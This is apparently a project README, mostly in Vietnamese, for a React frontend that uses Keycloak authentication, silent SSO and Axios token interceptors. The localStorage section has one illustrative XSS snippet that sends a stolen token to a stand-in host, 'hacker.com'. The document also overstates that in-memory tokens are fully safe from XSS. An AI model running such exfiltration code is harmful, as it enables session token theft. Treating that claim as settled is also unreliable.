# Keycloak Authentication - React Frontend

## 📚 Mục lục

1. [Tổng quan](#tổng-quan)
2. [Kiến trúc hệ thống](#kiến-trúc-hệ-thống)
3. [Token Storage - RAM vs localStorage](#token-storage---ram-vs-localstorage)
4. [Authentication Flow](#authentication-flow)
5. [Silent SSO - Auto Refresh](#silent-sso---auto-refresh)
6. [API Integration](#api-integration)
7. [Cấu hình](#cấu-hình)
8. [Hướng dẫn sử dụng](#hướng-dẫn-sử-dụng)

---

## 🎯 Tổng quan

Ứng dụng React e-commerce với:
- **Authentication**: Keycloak OAuth 2.0 / OpenID Connect
- **Token Storage**: In-Memory (RAM) - Secure approach
- **Auto Refresh**: Silent SSO để maintain session
- **Backend Integration**: Spring Boot Microservices qua API Gateway

### Tech Stack
- React 19 + TypeScript
- Keycloak.js + @react-keycloak/web
- Axios (HTTP client)
- React Router v6
- Tailwind CSS v3

---

## 🏗️ Kiến trúc hệ thống

```
┌─────────────┐
│   Browser   │
│  (Frontend) │
└──────┬──────┘
       │
       │ ① Login Request
       ▼
┌─────────────────┐
│   Keycloak      │ ← Port 8765
│ (Auth Server)   │
└────────┬────────┘
         │ ② JWT Token
         │
         ▼
┌─────────────────┐
│  React App      │ ← Port 3000
│ (keycloak.token)│   Token trong RAM
└────────┬────────┘
         │
         │ ③ API Call + Bearer Token
         ▼
┌─────────────────┐
│  API Gateway    │ ← Port 9191
│ (Spring Cloud)  │
└────────┬────────┘
         │ ④ Route to Services
         │
         ▼
┌─────────────────┐
│ Microservices   │
│ - User Service  │
│ - Product Svc   │
│ - File Service  │
└─────────────────┘
```

---

## 🔐 Token Storage - RAM vs localStorage

### ✅ RAM Storage (Hiện tại - Recommended)

**Token lưu ở đâu?**
```typescript
// Trong JavaScript object (RAM)
const keycloak = new Keycloak({...});

// Sau khi login:
keycloak.token = "eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9...";
keycloak.refreshToken = "eyJhbGciOiJIUzI1NiIsInR5cCIgOiAi...";
keycloak.authenticated = true;
```

**Đặc điểm:**
- ✅ **An toàn nhất** - XSS không đọc được
- ✅ **Production standard** - Best practice
- ⚠️ Token mất khi refresh page (nhưng có Silent SSO)
- ✅ Token tự động xóa khi đóng tab

### ❌ localStorage (Không dùng)

**Tại sao KHÔNG dùng localStorage?**

```javascript
// ❌ Dễ bị XSS attack
localStorage.setItem('token', token);

// Hacker có thể inject script:
<script>
  const stolenToken = localStorage.getItem('token');
  fetch('https://hacker.com/steal?token=' + stolenToken);
</script>
```

**So sánh:**

| Feature | RAM (Memory) | localStorage |
|---------|--------------|--------------|
| Security | ✅ Cao nhất | ❌ Dễ bị XSS |
| Persist after refresh | ⚠️ Không (có SSO) | ✅ Có |
| XSS Protection | ✅ Có | ❌ Không |
| Production | ✅ Khuyến nghị | ❌ Tránh |

---

## 🔄 Authentication Flow

### 1. Login Flow

```
User clicks "Login"
    ↓
keycloak.login() called
    ↓
Redirect to: http://localhost:8765/realms/authentication-service/protocol/openid-connect/auth
    ↓
User enters credentials
    ↓
Keycloak validates credentials
    ↓
✅ Success → Redirect back to app with authorization code
    ↓
Exchange code for tokens (PKCE flow)
    ↓
Tokens stored in keycloak instance (RAM):
    - keycloak.token (Access Token)
    - keycloak.refreshToken (Refresh Token)
    - keycloak.tokenParsed (Decoded JWT)
    ↓
onAuthSuccess event triggered
    ↓
Redirect to home page (/)
    ↓
Home page calls API with token
```

**Code:**
```typescript
// User clicks login
<button onClick={() => keycloak.login()}>
  Login
</button>

// After login success
const handleKeycloakEvent = (event: string) => {
  if (event === 'onAuthSuccess' && window.location.pathname !== '/') {
    window.location.href = '/';  // Redirect to home
  }
};
```

### 2. Registration Flow

```
User fills registration form
    ↓
POST http://localhost:9191/profile/api/v1/profiles
    ↓
Backend creates user in:
    - Keycloak (via Admin API)
    - Database (user profile)
    ↓
Success → Redirect to login
    ↓
User logs in with new credentials
```

**Note:** Registration goes through **Backend**, not Keycloak directly.

---

## 🔄 Silent SSO - Auto Refresh

### Vấn đề: Token mất khi refresh page

```
User login → Token trong RAM
    ↓
User refresh page (F5)
    ↓
JavaScript reload → Tất cả biến bị xóa
    ↓
keycloak.token = null ❌
```

### Giải pháp: Silent SSO

**Config:**
```typescript
const keycloakInitOptions = {
  onLoad: 'check-sso' as const,  // ← Key magic!
  silentCheckSsoRedirectUri: window.location.origin + '/silent-check-sso.html',
  pkceMethod: 'S256' as const,
};
```

**Flow chi tiết:**

```
① User login lần đầu
    ↓
② Keycloak tạo SESSION trên server
    ↓
③ Browser nhận httpOnly cookie:
    Cookie: AUTH_SESSION_ID=xxx; HttpOnly; Secure
    ↓
④ Access token lưu trong RAM
    keycloak.token = "eyJ..."
    ↓
⑤ User refresh page (F5)
    ↓
⑥ JavaScript reload → keycloak.token = null
    ↓
⑦ onLoad: 'check-sso' triggers
    ↓
⑧ Keycloak tạo hidden iframe
    <iframe src="/silent-check-sso.html" style="display:none">
    ↓
⑨ Iframe gửi request tới Keycloak server kèm cookie:
    GET http://localhost:8765/realms/.../auth
    Cookie: AUTH_SESSION_ID=xxx
    ↓
⑩ Keycloak server check session cookie
    ↓
⑪ Session còn valid? → YES ✅
    ↓
⑫ Server cấp token mới (KHÔNG cần user login lại)
    ↓
⑬ Token được set vào keycloak instance:
    keycloak.token = "new_token"
    keycloak.authenticated = true
    ↓
⑭ User VẪN đăng nhập! ✅
```

**File: `public/silent-check-sso.html`**
```html
<!DOCTYPE html>
<html>
<head>
    <title>SSO Silent Check</title>
</head>
<body>
    <script>
        parent.postMessage(location.href, location.origin);
    </script>
</body>
</html>
```

### Session Timeout

**Keycloak Session Settings:**
- SSO Session Idle: 30 minutes (default)
- SSO Session Max: 10 hours (default)

Sau khi hết session → User phải login lại.

---

## 🔌 API Integration

### 1. Axios Interceptor - Auto Add Token

**File: `src/config/axios.ts`**

```typescript
import axios from 'axios';
import keycloak from './keycloak';

const apiClient = axios.create({
  baseURL: 'http://localhost:9191',  // API Gateway
  headers: {
    'Content-Type': 'application/json',
  },
});

// ① Request interceptor: Add token to header
apiClient.interceptors.request.use(
  (config) => {
    // Lấy token từ Keycloak instance (RAM)
    if (keycloak.authenticated && keycloak.token) {
      config.headers.Authorization = `Bearer ${keycloak.token}`;
    }
    return config;
  },
  (error) => Promise.reject(error)
);

// ② Response interceptor: Auto refresh token
apiClient.interceptors.response.use(
  (response) => response,
  async (error) => {
    const originalRequest = error.config;

    // Token expired → Try refresh
    if (error.response?.status === 401 && !originalRequest._retry) {
      originalRequest._retry = true;

      try {
        // Keycloak auto refresh token
        const refreshed = await keycloak.updateToken(30);
        
        if (refreshed) {
          // Update header with new token
          originalRequest.headers.Authorization = `Bearer ${keycloak.token}`;
          return apiClient(originalRequest);  // Retry request
        }
      } catch (refreshError) {
        // Refresh failed → Redirect to login
        keycloak.login();
        return Promise.reject(refreshError);
      }
    }

    return Promise.reject(error);
  }
);

export default apiClient;
```

### 2. Service Layer

**File: `src/services/profileService.ts`**

```typescript
import apiClient from '../config/axios';
import type { ApiResponse, UserProfile } from '../types';

export const profileService = {
  // Get all users
  getAllUsers: async (): Promise<UserProfile[]> => {
    const response = await apiClient.get<ApiResponse<UserProfile[]>>(
      '/profile/api/v1/profiles/users'
    );
    return response.data.result || [];
  },

  // Get current user profile
  getMyProfile: async (): Promise<UserProfile> => {
    const response = await apiClient.get<ApiResponse<UserProfile>>(
      '/profile/api/v1/profiles/me'
    );
    return response.data.result!;
  },

  // Update profile
  updateMyProfile: async (data: UpdateUserProfileRequest): Promise<UserProfile> => {
    const response = await apiClient.put<ApiResponse<UserProfile>>(
      '/profile/api/v1/profiles/me',
      data
    );
    return response.data.result!;
  },
};
```

### 3. HTTP Request Example

**Request gửi đi:**
```http
GET /profile/api/v1/profiles/users HTTP/1.1
Host: localhost:9191
Authorization: Bearer eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9...
Content-Type: application/json
```

**Backend xử lý:**
1. API Gateway validate JWT với Keycloak
2. Extract user info từ token
3. Route request tới user-service
4. Return data

---

## ⚙️ Cấu hình

### 1. Environment Variables

**File: `.env`**
```env
# Keycloak Configuration
VITE_KEYCLOAK_URL=http://localhost:8765
VITE_KEYCLOAK_REALM=authentication-service
VITE_KEYCLOAK_CLIENT_ID=authentication-webapp

# API Gateway
VITE_API_GATEWAY_URL=http://localhost:9191
```

### 2. Keycloak Client Settings

**Admin Console:** `http://localhost:8765/admin`

**Realm:** `authentication-service`

**Client:** `authentication-webapp`

**Settings:**
```yaml
Client ID: authentication-webapp
Client Protocol: openid-connect
Access Type: public
Standard Flow Enabled: ON
Direct Access Grants Enabled: OFF
Valid Redirect URIs: 
  - http://localhost:3000/*
Web Origins:
  - http://localhost:3000
```

### 3. App Structure

```
src/
├── config/
│   ├── keycloak.ts          # Keycloak instance
│   └── axios.ts             # Axios client + interceptors
├── services/
│   ├── profileService.ts    # User profile API
│   └── productService.ts    # Product API
├── pages/
│   ├── HomePage.tsx         # Home + Users list
│   ├── RegisterPage.tsx     # Custom registration
│   ├── ProfilePage.tsx      # User profile
│   └── ProductsPage.tsx     # Products catalog
├── components/
│   └── Navbar.tsx           # Navigation + Auth status
├── types/
│   └── index.ts             # TypeScript types
└── App.tsx                  # Main app + Keycloak provider

public/
└── silent-check-sso.html    # Silent SSO iframe
```

---

## 📖 Hướng dẫn sử dụng

### 1. Start Services

**Backend:**
```bash
# Start Keycloak (port 8765)
# Start Eureka Server (port 8761)
# Start API Gateway (port 9191)
# Start User Service
```

**Frontend:**
```bash
cd webapp/keycloak-demo
npm install
npm run dev
# → http://localhost:3000
```

### 2. Register User

1. Mở: `http://localhost:3000/register`
2. Điền form:
   - Username
   - Email
   - Password
   - First/Last Name
3. Submit → Backend tạo user trong Keycloak + Database
4. Success → Auto redirect to login

### 3. Login

1. Click "Login" button
2. Nhập credentials
3. Success → Redirect to home
4. Home page tự động load users list

### 4. Test Token Flow

**Chrome DevTools (F12):**

**Console:**
```javascript
// Check authentication status
console.log('Authenticated:', keycloak.authenticated);

// View token
console.log('Token:', keycloak.token);

// Decode token
console.log('User info:', keycloak.tokenParsed);
```

**Network tab:**
1. Call API (vd: vào Profile page)
2. Click request `profiles/me`
3. Headers tab → Xem:
   ```
   Authorization: Bearer eyJhbGciOiJSUzI1NiIsInR5cCI6...
   ```

### 5. Test Refresh Page

1. Login vào app
2. F5 (Refresh page)
3. **Kết quả:** Vẫn đăng nhập ✅ (nhờ Silent SSO)

### 6. Logout

```typescript
<button onClick={() => keycloak.logout()}>
  Logout
</button>
```

---

## 🔍 Debugging

### Check Keycloak Session

**Browser DevTools → Application tab → Cookies:**
```
Name: AUTH_SESSION_ID
Value: xxx-xxx-xxx
Domain: localhost
Path: /
HttpOnly: ✓
Secure: -
SameSite: Lax
```

### Check Token Expiry

```javascript
const expiryTime = new Date(keycloak.tokenParsed.exp * 1000);
console.log('Token expires at:', expiryTime);

const timeLeft = keycloak.tokenParsed.exp - Math.floor(Date.now() / 1000);
console.log('Seconds until expiry:', timeLeft);
```

### Common Issues

**1. "Page not found" khi login**
- ✅ Check: `VITE_KEYCLOAK_URL` không có `/auth` suffix (Keycloak 26+)
- ✅ URL: `http://localhost:8765` (không phải `http://localhost:8765/auth`)

**2. Token không được gửi lên backend**
- ✅ Check: `keycloak.authenticated === true`
- ✅ Check: Axios interceptor có chạy không
- ✅ Check Network tab: Header `Authorization` có token không

**3. Refresh page bị mất đăng nhập**
- ✅ Check: File `silent-check-sso.html` có trong `public/` không
- ✅ Check: Keycloak session cookie còn valid không
- ✅ Check: `onLoad: 'check-sso'` trong init options

**4. CORS error**
- ✅ Check: API Gateway CORS config cho phép `http://localhost:3000`
- ✅ Check: Keycloak Web Origins setting

---

## 🎯 Best Practices

### Security

1. ✅ **NEVER** lưu token trong localStorage
2. ✅ **ALWAYS** dùng HTTPS trong production
3. ✅ **ALWAYS** validate token ở backend
4. ✅ Set proper CORS policy
5. ✅ Implement CSP (Content Security Policy)

### Performance

1. ✅ Token auto refresh trước khi hết hạn (30s)
2. ✅ Reuse Axios instance
3. ✅ Implement request caching nếu cần

### User Experience

1. ✅ Show loading state khi đang check SSO
2. ✅ Handle errors gracefully
3. ✅ Clear error messages
4. ✅ Redirect to login nếu session expired

---

## 📚 Tài liệu tham khảo

- [Keycloak Documentation](https://www.keycloak.org/documentation)
- [OAuth 2.0 RFC](https://datatracker.ietf.org/doc/html/rfc6749)
- [JWT Standard](https://jwt.io/)
- [@react-keycloak/web](https://github.com/react-keycloak/react-keycloak)
- [PKCE Flow](https://oauth.net/2/pkce/)

---

## 📝 License

MIT

---

**Created by:** Khanh Duc  
**Date:** 2025  
**Version:** 1.0.0
